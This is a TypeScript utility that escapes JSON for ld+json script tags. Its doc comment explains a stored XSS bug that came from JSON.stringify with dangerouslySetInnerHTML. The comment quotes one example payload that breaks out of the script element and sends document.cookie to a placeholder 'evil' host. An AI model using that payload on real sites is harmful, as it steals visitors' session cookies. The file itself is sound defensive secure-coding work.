/**
 * The ONE way this codebase turns an object into ld+json script content.
 *
 * ⛔ NEVER WRITE `dangerouslySetInnerHTML={{ __html: JSON.stringify(data) }}`.
 * That is the exact line that shipped a stored XSS on the homepage, and it
 * reads as obviously safe, which is why it survived five separate audit passes.
 *
 * THE BUG, PRECISELY
 * `JSON.stringify` escapes `"` and `\`. It does NOT escape `<`, `>` or `/`,
 * because those are legal inside a JSON string. But the output is not being
 * parsed as JSON first - it is pasted into an HTML document, and the HTML
 * parser ends a `<script>` element at the first literal `</script>` it sees,
 * wherever that appears, including inside what the author intended as a string.
 * So a testimonial reading
 *
 *     Great work.</script><script>fetch('https://evil/?c='+document.cookie)</script>
 *
 * serialises to exactly that text, the browser closes the ld+json block early,
 * and the second script is a real, executing script on every page rendering the
 * component. Verified 2026-08-13 against a real headless Chrome on a production
 * build: `window.__XSS_QUOTE__` and `window.__XSS_AUTHOR__` both came back true.
 *
 * WHY REACT DOES NOT SAVE YOU HERE
 * React escapes every string it renders as TEXT - the visible blockquote of
 * that same testimonial rendered harmlessly as `&lt;/script&gt;`. That is what
 * made this invisible: the page looks correct in a browser and in a screenshot.
 * `dangerouslySetInnerHTML` is the one place React is explicitly told not to
 * escape, and it is the only place this data went unescaped.
 *
 * WHY "ADMIN-ONLY" IS NOT A DEFENCE
 * Testimonials are entered at /admin/testimonials by the operator, so the
 * injector must be authenticated. That lowers the likelihood, not the impact:
 * the payload lands on the PUBLIC homepage and runs in every visitor's browser,
 * so one compromised or borrowed admin session becomes persistent XSS against
 * everyone who visits. An operator can also paste a quote copied from somewhere
 * else without reading its markup.
 *
 * THE FIX
 * Escape `<`, `>` and `&` as JSON `\uXXXX` sequences. Those are still valid
 * JSON and `JSON.parse` turns them straight back into the same characters, so
 * Google reads byte-identical structured data - but the HTML parser never sees
 * a `<` at all and cannot be talked into closing the element early. U+2028 and
 * U+2029 go with them: both are legal unescaped inside a JSON string and both
 * are line terminators to a JavaScript parser.
 */

/**
 * Code points that are safe in JSON but dangerous once pasted into HTML.
 *
 * ⚠️ Built from `String.fromCharCode` rather than written as literals ON
 * PURPOSE. U+2028 and U+2029 are INVISIBLE in an editor and in a diff, so a
 * literal pair here would look like an empty string to the next reader, and
 * would not survive a tool that rewrites this file in another encoding.
 */
const LINE_SEP = String.fromCharCode(0x2028);
const PARA_SEP = String.fromCharCode(0x2029);

const ESCAPES: Record<string, string> = {
  "<": "\\u003c",
  ">": "\\u003e",
  "&": "\\u0026",
  [LINE_SEP]: "\\u2028",
  [PARA_SEP]: "\\u2029",
};

const HTML_UNSAFE = new RegExp(`[<>&${LINE_SEP}${PARA_SEP}]`, "g");

/**
 * Serialise `data` for use as the body of a
 * `<script type="application/ld+json">` element.
 *
 * The result is valid JSON with identical parsed content, and contains no
 * character sequence the HTML parser can treat as markup.
 */
export function jsonLdScript(data: unknown): string {
  return JSON.stringify(data).replace(HTML_UNSAFE, (c) => ESCAPES[c]!);
}
